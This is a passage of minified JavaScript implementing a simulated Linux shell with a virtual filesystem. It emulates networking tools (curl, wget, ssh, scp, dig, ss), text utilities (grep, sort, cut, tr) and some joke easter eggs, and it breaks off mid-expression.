${a} packets transmitted, ${r.length} received, ${Math.round((1-r.length/a)*100)}% packet loss, time ${(a-1)*1e3}ms
`+(r.length?`rtt min/avg/max/mdev = ${Math.min(...r).toFixed(3)}/${(r.reduce((d,c)=>d+c,0)/r.length).toFixed(3)}/${Math.max(...r).toFixed(3)}/0.112 ms
`:"")),e.sh.note("ping",o[0]),r.length?0:1};L.host=e=>{let t=Ue(e,e.args[0]??"");if(!t)return e.out(`Host ${e.args[0]} not found: 3(NXDOMAIN)
`),1;e.out(`${e.args[0]} has address ${t}
`)};L.nslookup=e=>{let t=Ue(e,e.args[0]??"");return e.out(`Server:		127.0.0.53
Address:	127.0.0.53#53

${t?`Non-authoritative answer:
Name:	${e.args[0]}
Address: ${t}

`:`** server can't find ${e.args[0]}: NXDOMAIN

`}`),t?0:1};L.dig=e=>{let t=e.args.includes("+short"),o=e.args.find(s=>!/^[+@-]/.test(s)&&!/^(A|MX|TXT|NS)$/.test(s))??"",n=Ue(e,o);if(t){n&&e.out(n+`
`);return}e.out(`
; <<>> DiG 9.18.28 <<>> ${o}
;; global options: +cmd
;; Got answer:
;; ->>HEADER<<- opcode: QUERY, status: ${n?"NOERROR":"NXDOMAIN"}, id: 41822

;; QUESTION SECTION:
;${o}.			IN	A
${n?`
;; ANSWER SECTION:
${o}.		300	IN	A	${n}
`:""}
;; Query time: 2 msec
;; SERVER: 127.0.0.53#53(127.0.0.53) (UDP)

`)};L.ss=e=>{let t=e.args.join("").replace(/-/g,""),o=e.sh.net.listen??[],n=t.includes("p")&&e.who.name==="root",s=t.includes("u")===t.includes("t");if(t.includes("l"))e.out((s?ge("Netid",6):"")+ge("State",9)+"Recv-Q Send-Q Local Address:Port  Peer Address:Port "+(t.includes("p")?"Process":"")+`
`+o.filter(r=>t.includes("u")&&r.proto==="udp"||t.includes("t")&&r.proto==="tcp"||!/[tu]/.test(t)).map(r=>`${s?ge(r.proto,6):""}${ge(r.proto==="udp"?"UNCONN":"LISTEN",9)}0      ${ge(r.proto==="udp"?0:128,6)} ${ie(`${r.addr}:${r.port}`,18)}  ${ie(r.addr.includes("::")?"[::]:*":"0.0.0.0:*",17)} ${n?`users:(("${r.name}",pid=${r.pid},fd=3))`:""}
`).join(""));else{let a=[{local:`${e.sh.net.ip??"10.20.4.17"}:22`,peer:"10.20.4.31:51544",name:"sshd",pid:2412},...(e.sh.net.conns??[]).filter(l=>e.sh.procs.get(l.pid))];e.out(ge("State",7)+"Recv-Q Send-Q "+ie("Local Address:Port",22)+" "+ie("Peer Address:Port",22)+(t.includes("p")?" Process":"")+`
`+a.map(l=>`ESTAB  0      0      ${ie(l.local,22)} ${ie(l.peer,22)}${n?` users:(("${l.name}",pid=${l.pid},fd=5))`:""}
`).join(""))}};L.traceroute=async e=>{let t=e.args.at(-1)??"",o=Ue(e,t);if(!o)return e.err(`${t}: Name or service not known
`),2;e.out(`traceroute to ${t} (${o}), 30 hops max, 60 byte packets
`);let n=e.sh.net.ip??"10.20.4.17",s=n.replace(/\d+$/,"1"),r=o.replace(/\d+$/,"1")===s?[[t,o]]:[["_gateway",s],[t,o]];for(let a=0;a<r.length;a++)await e.wait(200),e.out(` ${a+1}  ${r[a][0]} (${r[a][1]})  ${(.3+a*.4).toFixed(3)} ms  ${(.31+a*.4).toFixed(3)} ms  ${(.29+a*.4).toFixed(3)} ms
`)};var go=(e,t)=>{/^\w+:\/\//.test(t)||(t="http://"+t);let o=/^(\w+):\/\/([^/:?]+)(?::(\d+))?([^#]*)/.exec(t);if(!o)return{e:3};let[,n,s,,r]=o;if(!Ue(e,s))return{e:6,h:s};let l=`${n}://${s}${r||"/"}`,d=e.sh.net.http?.[l],c=Object.keys(e.sh.net.http??{}).some(h=>h.startsWith(`${n}://${s}/`));return!d&&!c?{e:7,h:s,port:o[3]??(n==="https"?443:80)}:{h:s,path:r||"/",proto:n,status:d?.status??(d?200:404),headers:{Server:"nginx/1.24.0 (Ubuntu)",Date:me("%a, %d %b %Y %H:%M:%S GMT",e.sh.now()),"Content-Type":d?.type??"text/html","Content-Length":(d?d.body:an).length,Connection:"keep-alive",...d?.headers},body:d?d.body:an,bin:d?.bin}},an=`<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.24.0 (Ubuntu)</center>
</body>
</html>
`,wo={200:"OK",301:"Moved Permanently",302:"Found",403:"Forbidden",404:"Not Found",500:"Internal Server Error"};L.curl=async e=>{let[t,o]=X(e,"o:OIsSLivX:d:H:fkA:u:w:",{head:"I",silent:"s",location:"L",include:"i",verbose:"v","output:":"o","request:":"X","data:":"d","header:":"H",fail:"f","user-agent:":"A"},{code:2});if(!o.length)throw new Q("curl: try 'curl --help' or 'curl --manual' for more information",2);let n=o[0],s=go(e,n);for(let d=0;t.L&&s.headers?.Location&&d<5;d++)s=go(e,s.headers.Location);if(s.e)return(!t.s||t.S)&&e.err(s.e===6?`curl: (6) Could not resolve host: ${s.h}
`:s.e===7?`curl: (7) Failed to connect to ${s.h} port ${s.port} after 3 ms: Couldn't connect to server
`:`curl: (3) URL rejected: Malformed input to a URL function
`),s.e;e.sh.note("http",n,s.status);let r=`HTTP/1.1 ${s.status} ${wo[s.status]??""}
`+Object.entries(s.headers).map(([d,c])=>`${d}: ${c}
`).join("")+`
`;if(t.v&&e.err(`*   Trying ${Ue(e,s.h)}:80...
* Connected to ${s.h} (${Ue(e,s.h)}) port 80
> ${t.X??(t.I?"HEAD":t.d?"POST":"GET")} ${s.path} HTTP/1.1
> Host: ${s.h}
> User-Agent: ${t.A??"curl/8.5.0"}
> Accept: */*
>
`+r.split(`
`).filter(Boolean).map(d=>"< "+d+`
`).join("")+`<
`),t.f&&s.status>=400)return e.err(`curl: (22) The requested URL returned error: ${s.status}
`),22;let a=t.O?de(s.path.split("?")[0]):t.o,l=t.I?r:(t.i?r:"")+s.body;if(t.O&&!a)return e.err(`curl: Remote file name has no length!
`),23;if(a)e.vfs.write(e.abs(a),l,e.who,{bin:!!s.bin}),e.sh.note("wrote",e.abs(a)),t.s||e.err(`  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
100 ${ie(s.body.length,5)}  100 ${ie(s.body.length,5)}    0     0  48210      0 --:--:-- --:--:-- --:--:-- 48321
`);else{if(s.bin&&e.tty)return e.err(`Warning: Binary output can mess up your terminal. Use "--output -" to tell curl to output it to your terminal anyway, or consider "--output <FILE>" to save to a file.
`),23;e.out(l)}t.w&&e.out(t.w.replace(/%\{http_code\}/g,s.status).replace(/\\n/g,`
`))};L.wget=async e=>{let[t,o]=X(e,"O:qcP:",{quiet:"q","output-document:":"O"});if(!o.length)throw new Q(`wget: missing URL
Usage: wget [OPTION]... [URL]...

Try \`wget --help' for more options.`);let n=/^\w+:/.test(o[0])?o[0]:"http://"+o[0],s=go(e,n),r=l=>{t.q||e.err(l)};if(r(`--${me("%F %T",e.sh.now())}--  ${n}
`),s.e)return r(s.e===6?`Resolving ${s.h} (${s.h})... failed: Name or service not known.
wget: unable to resolve host address '${s.h}'
`:`Connecting to ${s.h}... failed: Connection refused.
`),4;if(e.sh.note("http",n,s.status),r(`Resolving ${s.h} (${s.h})... ${Ue(e,s.h)}
Connecting to ${s.h} (${s.h})|${Ue(e,s.h)}|:80... connected.
HTTP request sent, awaiting response... ${s.status} ${wo[s.status]}
`),s.status>=400)return r(`${me("%F %T",e.sh.now())} ERROR ${s.status}: ${wo[s.status]}.
`),8;let a=t.O??(de(s.path.split("?")[0])||"index.html");if(a==="/"&&(a="index.html"),!t.O){let l=a;for(let d=1;e.vfs.exists(e.abs(a));d++)a=`${l}.${d}`}t.P&&(a=t.P+"/"+a),r(`Length: ${s.body.length} (${We(s.body.length)}) [${s.headers["Content-Type"]}]
Saving to: '${a}'

`),e.tty&&!t.q&&await e.wait(250),e.vfs.write(e.abs(a),s.body,e.who,{bin:!!s.bin}),e.sh.note("wrote",e.abs(a)),r(`${ge(a.slice(0,20),20)}100%[===================>] ${ie(We(s.body.length),7)}  --.-KB/s    in 0s

${me("%F %T",e.sh.now())} (42.1 MB/s) - '${a}' saved [${s.body.length}/${s.body.length}]

`)};async function un(e,t){let[o,n]=t.includes("@")?t.split("@"):[e.who.name,t],s=Object.keys(e.sh.net.remote??{}).find(l=>l===n||l.split(".")[0]===n);if(!s)return e.err(Ue(e,n)?`ssh: connect to host ${n} port 22: Connection refused
`:`ssh: Could not resolve hostname ${n}: Name or service not known
`),null;let r=e.sh.net.remote[s],a=e.who.home+"/.ssh/known_hosts";if(!(e.vfs.tryGet(a)?.data??"").includes(n)){e.out(`The authenticity of host '${n} (${Ue(e,s)??"10.20.4.60"})' can't be established.
ED25519 key fingerprint is ${r.fingerprint}.
This key is not known by any other names.
`);let l=await e.term.ask("Are you sure you want to continue connecting (yes/no/[fingerprint])? ");if(l.trim()!=="yes"&&l.trim()!==r.fingerprint)return e.err(`Host key verification failed.
`),null;e.vfs.exists(xe(a))||e.vfs.mkdir(xe(a),e.who,{mode:448}),e.vfs.write(a,`${n} ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI${btoa(n).slice(0,20)}
`,e.who,{append:!0}),e.err(`Warning: Permanently added '${n}' (ED25519) to the list of known hosts.
`)}for(let l=0;l<3;l++){let d=await e.term.ask(`${o}@${n}'s password: `,{secret:!0});if(r.users[o]&&d===r.users[o].password)return{R:r,u:o,h:n};e.err(`Permission denied, please try again.
`)}return e.err(`${o}@${n}: Permission denied (publickey,password).
`),null}L.ssh=async e=>{let[,t]=X(e,"p:i:vN",{},{stopAtFirst:!0});if(!t[0])throw new Q("usage: ssh [-p port] [-i identity_file] destination [command [argument ...]]",255);let o=await un(e,t[0]);if(!o)return 255;let n=()=>{e.sh.vfs=o.R.vfs,e.sh.host=o.R.host,e.sh.procs=o.R.procs??e.sh.procs;let r=e.sh.users;e.sh.users={...r,...o.R.users},e.sh.login(o.u)},s=e.sh.users;if(t.length>1){e.sh.pushFrame("ssh",n);try{let{parse:r}=await Promise.resolve().then(()=>(gt(),Vo));return await e.sh.exec(r(t.slice(1).join(" ")),e.io)}finally{e.sh.popFrame(),e.sh.users=s}}e.sh.pushFrame("ssh",n),e.sh.frames.at(-1).users=s,e.sh.frames.at(-1).label=o.h,e.out(`Welcome to Ubuntu 24.04.1 LTS (GNU/Linux 6.8.0-49-generic x86_64)

Last login: Tue Nov 17 18:02:11 2026 from 10.20.4.8
`),e.sh.note("ssh",o.h)};L.scp=async e=>{let[,t]=X(e,"rP:i:q");if(t.length<2)throw new Q("usage: scp [-r] source ... target");let[o,n]=[t[0],t.at(-1)],s=/^([^/:]+):(.*)$/,r=s.exec(o),a=s.exec(n);if(!r==!a)return e.err(`scp: one side must be remote, like user@host:/path
`),1;let l=await un(e,(r??a)[1]);if(!l)return 255;let d={name:l.u,...l.R.users[l.u]},c=h=>ce(h||".",d.home);try{if(r){let h=c(r[2]),p=l.R.vfs.get(h,{who:d});l.R.vfs.read(h,d);let u=e.abs(n);e.vfs.tryGet(u)?.t==="d"&&(u=ce(de(h),u)),e.vfs.write(u,p.data,e.who,{bin:p.bin}),e.sh.note("wrote",u),e.out(`${ge(de(h),45)} 100% ${ie(l.R.vfs.size(p),6)}     1.1MB/s   00:00    
`)}else{let h=Zt(e,o),p=c(a[2]);l.R.vfs.tryGet(p)?.t==="d"&&(p=ce(de(e.abs(o)),p)),l.R.vfs.write(p,h.data,d,{bin:h.bin}),e.sh.note("scp-up",p),e.out(`${ge(de(o),45)} 100% ${ie(e.vfs.size(h),6)}     1.1MB/s   00:00    
`)}}catch(h){if(!(h instanceof ne))throw h;return e.err(`scp: ${(r??a)[2]}: ${h.message}
`),1}};L.nano=async e=>{let t=e.args.filter(n=>!/^[-+]/.test(n))[0];if(!e.term?.nano)return 1;let o=t&&e.abs(t);if(o&&e.vfs.tryGet(o,{who:e.who})?.t==="d")return e.err(`"${t}" is a directory
`),1;await e.term.nano(o,t,e)};L.vim=async e=>{let t=e.args.filter(o=>!/^[-+]/.test(o))[0];if(!e.term?.vim)return 1;await e.term.vim(t&&e.abs(t),t,e)};L.vi=L.vim;L.sl=async e=>{e.sh.note("egg","sl"),await e.term.train?.()};L.cowsay=e=>{let t=(e.args.join(" ")||e.stdin?.trim()||"Moo?").match(/.{1,38}(\s|$)|.{1,38}/g).map(n=>n.trim()),o=Math.max(...t.map(n=>n.length));e.out(` ${"_".repeat(o+2)}
${t.map((n,s)=>t.length===1?`< ${n.padEnd(o)} >`:`${s===0?"/":s===t.length-1?"\\":"|"} ${n.padEnd(o)} ${s===0?"\\":s===t.length-1?"/":"|"}`).join(`
`)}
 ${"-".repeat(o+2)}
        \\   ^__^
         \\  (oo)\\_______
            (__)\\       )\\/\\
                ||----w |
                ||     ||
`),e.sh.note("egg","cowsay")};var ln=["There is no cloud. It is just someone else's computer.","To understand recursion, first understand recursion.",`It is not DNS.
There is no way it is DNS.
It was DNS.`,"A backup you have never restored is a rumour.","The S in IoT stands for security.","Works on my machine. Ship the machine.","Passwords are like underwear: change them, do not share them, and keep them off your desk.","chmod 777 fixes everything, including your weekend plans."],_s=0;L.fortune=e=>{e.out(ln[_s++%ln.length]+`
`),e.sh.note("egg","fortune")};L.cmatrix=async e=>{e.sh.note("egg","cmatrix"),await e.term.matrix?.()};L.make=e=>e.args.join(" ")==="me a sandwich"?(e.who.name==="root"?(e.out(`Okay.
`),e.sh.note("egg","sandwich")):e.out(`What? Make it yourself.
`),0):(e.err(e.args[0]?`make: *** No rule to make target '${e.args[0]}'.  Stop.
`:`make: *** No targets specified and no makefile found.  Stop.
`),2);L["xdg-open"]=e=>{let t=e.args[0];if(!t)throw new Q("xdg-open: no file or URL given");let o=/^https?:/.test(t)?t:e.vfs.read(e.abs(t),e.who),n=/https?:\/\/\S+/.exec(o);if(!n)return e.err(`xdg-open: no application knows how to open this
`),4;e.sh.note("open-link",n[0])};L.emacs=e=>{e.out(`emacs is a great operating system. It just lacks a decent editor.
Try nano or vim.
`),e.sh.note("egg","emacs")};function vo(e,t=[],o){let n=new Set([...t,".","[",":"]);for(let s of Object.keys(L))n.has(s)||o.has(s)&&!["echo","pwd","test","true","false","printf","kill"].includes(s)||e.put("/usr/bin/"+s,{data:it+s,bin:!0,mode:s==="sudo"||s==="su"||s==="passwd"?2541:493,mtime:Date.UTC(2026,3,8)})}at();Ne();gt();var Is=Array.from({length:64},(e,t)=>Math.floor(Math.abs(Math.sin(t+1))*4294967296)|0),Ps=[7,12,17,22,5,9,14,20,4,11,16,23,6,10,15,21];function mn(e){let t=e.length,o=(t+72>>6)*64||64,n=new Uint8Array(o);n.set(e),n[t]=128;let s=new DataView(n.buffer);s.setUint32(o-8,t*8>>>0,!0),s.setUint32(o-4,Math.floor(t/2**29),!0);let r=1732584193,a=-271733879,l=-1732584194,d=271733878;for(let h=0;h<o;h+=64){let p=r,u=a,m=l,f=d;for(let w=0;w<64;w++){let g=w>>4,y,b;g===0?(y=u&m|~u&f,b=w):g===1?(y=f&u|~f&m,b=(5*w+1)%16):g===2?(y=u^m^f,b=(3*w+5)%16):(y=m^(u|~f),b=7*w%16),y=y+p+Is[w]+s.getInt32(h+b*4,!0)|0,p=f,f=m,m=u;let C=Ps[g*4+w%4];u=u+(y<<C|y>>>32-C)|0}r=r+p|0,a=a+u|0,l=l+m|0,d=d+f|0}let c=new DataView(new ArrayBuffer(16));return[r,a,l,d].forEach((h,p)=>c.setInt32(p*4,h,!0)),[...new Uint8Array(c.buffer)].map(h=>h.toString(16).padStart(2,"0")).join("")}var Rs=e=>new TextEncoder().encode(e).length;function Ct(e,{ext:t=!1,fixed:o=!1,i:n=!1,flags:s=""}={}){if(o)e=e.replace(/[.*+?^${}()|[\]\\]/g,"\\$&");else{let r="",a=0;for(;a<e.length;){let l=e[a];if(l==="["){let d=a+1;for(e[d]==="^"&&d++,e[d]==="]"&&d++;d<e.length&&e[d]!=="]";)e[d]==="["&&e[d+1]===":"&&(d=e.indexOf(":]",d)+1),d++;if(d>=e.length)throw new Q("grep: Unmatched [, [^, [:, [., or [=",2);r+="["+Bt(e.slice(a+1,d)).replace(/\\(?![sdw\][-])/g,"\\\\").replace(/^(\^?)\]/,"$1\\]")+"]",a=d+1;continue}if(l==="\\"){let d=e[a+1]??"";a+=2,!t&&"(){}|+?".includes(d)&&d?r+=d:d==="<"||d===">"?r+="\\b":r+="\\"+d;continue}!t&&"(){}|+?".includes(l)?r+="\\"+l:!t&&l==="*"&&(r===""||r==="^")?r+="\\*":r+=l,a++}e=r}try{return new RegExp(e,s+(n?"i":""))}catch{throw new Q("Invalid regular expression",2)}}L.cat=e=>{let[t,o]=X(e,"nbsAETv",{number:"n","number-nonblank":"b","squeeze-blank":"s","show-all":"A"}),n=e.input(o);t.A&&(t.E=t.T=!0);let s=0,r=!1;for(let{text:a}of n){if(!(t.n||t.b||t.s||t.E||t.T)){e.out(a);continue}for(let l of we(a))t.s&&l===""&&r||(r=l==="",t.T&&(l=l.replace(/\t/g,"^I").replace(/\r/g,"^M")),e.out(((t.b?l!=="":t.n)?String(++s).padStart(6)+"	":"")+l+(t.E?"$":"")+`
`))}return n.bad};L.tac=e=>{let t=e.input(e.args);for(let{text:o}of t)e.out(we(o).reverse().map(n=>n+`
`).join(""));return t.bad};L.rev=e=>{let t=e.input(e.args);for(let{text:o}of t)e.out(we(o).map(n=>[...n].reverse().join("")+`
`).join(""));return t.bad};var wn=e=>async t=>{let o=t.args.map(c=>/^-\d+$/.test(c)?"-n"+c.slice(1):c),[n,s]=X({...t,args:o},"n:c:qvfF",{"lines:":"n","bytes:":"c",follow:"f"}),r=String(n.n??"10"),a=parseInt(r.replace("+",""),10);if(Number.isNaN(a))throw new Q(`${t.name}: invalid number of lines: '${n.n}'`);let l=t.input(s),d=!0;for(let{name:c,text:h,path:p}of l){if((l.length>1||n.v)&&!n.q&&t.out(`${d?"":`
`}==> ${c==="-"?"standard input":c} <==
`),d=!1,n.c){let f=+n.c;t.out(e?h.slice(-f):h.slice(0,f));continue}let u=we(h),m=e?r[0]==="+"?u.slice(a-1):a?u.slice(-a):[]:(a<0,u.slice(0,a));if(t.out(m.map(f=>f+`
`).join("")),e&&(n.f||n.F)&&p){let f=h.length;for(;;){await t.wait(400);let w=t.vfs.read(p,t.who);w.length>f&&t.out(w.slice(f)),f=w.length}}}return l.bad};L.head=wn(!1);L.tail=wn(!0);L.less=async e=>{let[,t]=X(e,"NSRiFX");if(!t.length&&e.stdin==null)return e.err(`Missing filename ("less --help" for help)
`),1;let o=e.input(t);if(!o.length)return 1;let n=o.map(s=>s.text).join("");return e.tty&&e.term?await e.term.pager(n,{title:t[0]??"(standard input)",numbers:e.args.includes("-N")}):e.out(n),o.bad};L.more=L.less;L.wc=e=>{let[t,o]=X(e,"lwcmL",{lines:"l",words:"w",bytes:"c",chars:"m"}),n=!(t.l||t.w||t.c||t.m||t.L),s=e.input(o),r=s.map(({name:c,text:h})=>({name:c,l:(h.match(/\n/g)||[]).length,w:(h.match(/\S+/g)||[]).length,c:Rs(h),m:[...h].length,L:Math.max(0,...we(h).map(p=>p.length))}));r.length>1&&r.push(r.reduce((c,h)=>({name:"total",l:c.l+h.l,w:c.w+h.w,c:c.c+h.c,m:c.m+h.m,L:Math.max(c.L,h.L)})));let a=["l","w","m","c","L"].filter(c=>t[c]||n&&c!=="m"&&c!=="L"),l=a.length===1&&r.length===1,d=o.length||l?Math.max(1,...r.flatMap(c=>a.map(h=>String(c[h]).length))):7;return e.out(r.map(c=>a.map(h=>String(c[h]).padStart(l?0:d)).join(" ")+(c.name==="-"?"":" "+c.name)+`
`).join("")),s.bad};L.nl=e=>{let[t,o]=X(e,"b:w:"),n=e.input(o),s=0;for(let{text:r}of n)e.out(we(r).map(a=>(a||t.b==="a"?String(++s).padStart(+(t.w??6))+"	"+a:" ".repeat(+(t.w??6)+1)+a)+`
`).join(""));return n.bad};L.fold=e=>{let[t,o]=X(e,"w:s"),n=+(t.w??80),s=e.input(o);for(let{text:r}of s)for(let a of we(r)){for(;a.length>n;){let l=n;if(t.s){let d=a.lastIndexOf(" ",n-1);d>0&&(l=d+1)}e.out(a.slice(0,l)+`
`),a=a.slice(l)}e.out(a+`
`)}return s.bad};L.grep=e=>{let o=e.args.map(y=>/^-\d+$/.test(y)?"-C"+y.slice(1):y),[n,s]=X({...e,args:o},"ivnclLrRwxqohHsEFGPaA:B:C:m:e:f:I",{"ignore-case":"i","invert-match":"v","line-number":"n",count:"c","files-with-matches":"l",recursive:"r","word-regexp":"w","only-matching":"o",quiet:"q",color:"color","color:":"color","include:":"inc","exclude:":"exc","exclude-dir:":"exd","extended-regexp":"E","fixed-strings":"F","max-count:":"m","no-filename":"h","context:":"C","after-context:":"A","before-context:":"B"},{code:2}),r=n.e!==void 0?[n.e]:n.f?we(e.vfs.read(e.abs(n.f),e.who)):null;if(!r){if(!s.length)throw new Q(`Usage: grep [OPTION]... PATTERNS [FILE]...
Try 'grep --help' for more information.`,2);r=s.shift().split(`
`)}let a=n.E||n.P||e.name==="egrep",l=r.map(y=>{let b=Ct(y,{ext:a,fixed:n.F||e.name==="fgrep",i:n.i,flags:"g"});return n.w&&(b=new RegExp(`(?<!\\w)(?:${b.source})(?!\\w)`,b.flags)),n.x&&(b=new RegExp(`^(?:${b.source})$`,b.flags)),b}),d=n.r||n.R,c=e.tty&&n.color!=="never"||n.color==="always",h=1,p=0,u=[];if(e.sh.note("grep",r.join("|")),d)for(let y of s.length?s:["."]){let b=e.abs(y);if(!e.vfs.exists(b)){e.err(`grep: ${y}: No such file or directory
`),p=2;continue}let C=H=>y==="."&&!s.length?H.slice(b.length+1):y.replace(/\/$/,"")+H.slice(b.length);for(let H of e.vfs.descend(b,e.who,0,A=>{n.s||e.err(`grep: ${C(A)}: Permission denied
`),p=2})){if(H.node.t!=="f")continue;let A=de(H.path);if(!(n.inc&&!Ve(n.inc).test(A))&&!(n.exc&&Ve(n.exc).test(A))&&!(n.exd&&H.path.slice(b.length).split("/").some(P=>Ve(n.exd).test(P))))try{u.push({name:C(H.path),text:e.vfs.read(H.path,e.who),bin:H.node.bin,path:H.path})}catch(P){n.s||e.err(`grep: ${C(H.path)}: ${P.message}
`),p=2}}}else{for(let b of s)e.vfs.tryGet(e.abs(b),{who:e.who})?.t==="d"&&(e.err(`grep: ${b}: Is a directory
`),p=2);let y=e.input(s.filter(b=>e.vfs.tryGet(e.abs(b),{who:e.who})?.t!=="d").length||!s.length?s.filter(b=>e.vfs.tryGet(e.abs(b),{who:e.who})?.t!=="d"):["/dev/null_"]);y.bad&&(p=2),u.push(...s.length&&!y.length?[]:y)}let m=!n.h&&(n.H||d||s.length>1),f=+(n.A??n.C??0),w=+(n.B??n.C??0),g=!1;for(let{name:y,text:b,bin:C}of u){let H=we(b),A=[];for(let S=0;S<H.length&&!(l.some(v=>(v.lastIndex=0,v.test(H[S])))!==!!n.v&&(A.push(S),n.m&&A.length>=+n.m));S++);if(A.length&&(h=0),n.q)continue;let P=y==="-"?"(standard input)":y,_=(S,R)=>(m?c?le.mag+P+le.r+le.cyn+R+le.r:P+R:"")+(n.n?c?le.grn+(S+1)+le.r+le.cyn+R+le.r:S+1+R:"");if(n.l){A.length&&e.out(P+`
`);continue}if(n.L){A.length||e.out(P+`
`);continue}if(n.c){e.out((m?P+":":"")+A.length+`
`);continue}if(C&&A.length&&!n.a){e.out(`grep: ${P}: binary file matches
`);continue}if(n.o){for(let S of A)for(let R of l)for(let v of H[S].matchAll(new RegExp(R.source,R.flags)))v[0]&&e.out(_(S,":")+(c?le.red+v[0]+le.r:v[0])+`
`);continue}let G=new Set(A),j=-1,O=S=>{if(!c||n.v)return S;for(let R of l)S=S.replace(R,v=>v&&le.red+v+le.r);return S};if(!f&&!w)e.out(A.map(S=>_(S,":")+O(H[S])+`
`).join(""));else for(let S of A)for(let R=Math.max(0,S-w);R<=Math.min(H.length-1,S+f);R++)R<=j||((j>=0&&R>j+1||j<0&&g)&&e.out((c?le.cyn:"")+"--"+(c?le.r:"")+`
`),e.out(G.has(R)?_(R,":")+O(H[R])+`
`:_(R,"-")+H[R]+`
`),j=R,g=!0)}return h===0?0:p||h};L.egrep=L.grep;L.fgrep=L.grep;var ko=e=>{let t=/^\s*(-?\d*\.?\d+)/.exec(e);return t?+t[1]:0},fn=e=>{let t=/^\s*(-?\d*\.?\d+)([KMGTP]?)/i.exec(e);return t?+t[1]*1024**("KMGTP".indexOf((t[2]||"").toUpperCase())+1||0):0};L.sort=e=>{let[t,o]=X(e,"nrufhVbk:t:o:cM",{"numeric-sort":"n",reverse:"r",unique:"u","ignore-case":"f","human-numeric-sort":"h","key:":"k","field-separator:":"t","output:":"o","version-sort":"V"},{code:2}),n=e.input(o),s=n.flatMap(g=>we(g.text)),r=t.k&&/^(\d+)(?:\.\d+)?([a-zA-Z]*)(?:,(\d+)([a-zA-Z]*))?$/.exec(t.k);if(t.k&&!r)throw new Q(`sort: invalid number at field start: invalid count at start of '${t.k}'`,2);let a=r?r[2]+(r[4]??""):"",l=t.n||/n/.test(a),d=t.h||/h/.test(a),c=t.r||/r/.test(a),h=g=>r?(t.t?g.split(t.t==="\\t"?"	":t.t):g.trim().split(/\s+/)).slice(+r[1]-1,r[3]?+r[3]:void 0).join(t.t??" "):g,p=g=>g.toLowerCase().replace(/[^a-z0-9]/gi,""),u=(g,y)=>{let b=p(g),C=p(y);return b<C?-1:b>C||g<y?1:g>y?-1:0},m=g=>g.split(/(\d+)/).map(y=>/^\d+$/.test(y)?y.padStart(12,"0"):y).join(""),f=(g,y)=>{let b=h(g),C=h(y);return l?ko(b)-ko(C):d?fn(b)-fn(C):t.V?m(b)<m(C)?-1:m(b)>m(C)?1:0:t.f?u(b.toLowerCase(),C.toLowerCase()):u(b,C)};if(t.c){for(let g=1;g<s.length;g++)if(f(s[g-1],s[g])>0)return e.err(`sort: ${o[0]??"-"}:${g+1}: disorder: ${s[g]}
`),1;return 0}s.sort((g,y)=>(c?-1:1)*(f(g,y)||0)||(r||l||d?(c?-1:1)*u(g,y):0)),t.u&&(s=s.filter((g,y)=>!y||f(s[y-1],g)!==0));let w=s.map(g=>g+`
`).join("");return t.o?e.vfs.write(e.abs(t.o),w,e.who):e.out(w),n.bad?2:0};L.uniq=e=>{let[t,o]=X(e,"cduif:",{count:"c",repeated:"d",unique:"u","ignore-case":"i"}),n=e.input(o.slice(0,1)),s=[],r=a=>(t.f&&(a=a.trim().split(/\s+/).slice(+t.f).join(" ")),t.i?a.toLowerCase():a);for(let a of we(n[0]?.text??""))s.length&&r(s.at(-1)[0])===r(a)?s.at(-1)[1]++:s.push([a,1]);return e.out(s.filter(([,a])=>(!t.d||a>1)&&(!t.u||a===1)).map(([a,l])=>(t.c?String(l).padStart(7)+" ":"")+a+`
`).join("")),n.bad};var Ds=(e,t)=>{let o=t.split(",").map(n=>{let s=/^(\d*)(-?)(\d*)$/.exec(n);if(!s||!s[1]&&!s[3])throw new Q(`cut: invalid field range
Try 'cut --help' for more information.`);return s[2]?[+(s[1]||1),+(s[3]||1/0)]:[+s[1],+s[1]]});if(o.some(([n])=>n===0))throw new Q(`cut: fields are numbered from 1
Try 'cut --help' for more information.`);return n=>o.some(([s,r])=>n>=s&&n<=r)};L.cut=e=>{let[t,o]=X(e,"d:f:c:b:s",{"delimiter:":"d","fields:":"f","characters:":"c","output-delimiter:":"od",complement:"comp","only-delimited":"s"}),n=t.f??t.c??t.b;if(!n)throw new Q(`cut: you must specify a list of bytes, characters, or fields
Try 'cut --help' for more information.`);if(t.d&&t.d.length>1)throw new Q(`cut: the delimiter must be a single character
Try 'cut --help' for more information.`);let s=Ds(e,n),r=t.comp?d=>!s(d):s,a=t.d??"	",l=e.input(o);for(let{text:d}of l)e.out(we(d).filter(c=>!(t.f&&t.s&&!c.includes(a))).map(c=>(t.f?c.includes(a)?c.split(a).filter((h,p)=>r(p+1)).join(t.od??a):c:[...c].filter((h,p)=>r(p+1)).join(""))+`
`).join(""));return l.bad};L.paste=e=>{let[t,o]=X(e,"d:s"),n=e.input(o),s=t.d??"	",r=n.map(a=>we(a.text));return t.s?e.out(r.map(a=>a.join(s)+`
`).join("")):e.out(Array.from({length:Math.max(0,...r.map(a=>a.length))},(a,l)=>r.map(d=>d[l]??"").join(s)+`
`).join("")),n.bad};L.tr=e=>{let[t,o]=X(e,"dscC",{delete:"d","squeeze-repeats":"s",complement:"c"});if(!o.length)throw new Q(`tr: missing operand
Try 'tr --help' for more information.`);if(o.length<2&&!t.d&&!t.s)throw new Q(`tr: missing operand after '${o[0]}'
Two strings must be given when translating.
Try 'tr --help' for more information.`);let n=m=>{m=m.replace(/\[:(\w+):\]/g,(g,y)=>({lower:"a-z",upper:"A-Z",digit:"0-9",alpha:"A-Za-z",alnum:"A-Za-z0-9",space:` 	
\r\f\v`,blank:" 	",punct:"!-/:-@[-`{-~"})[y]??"").replace(/\\n/g,`
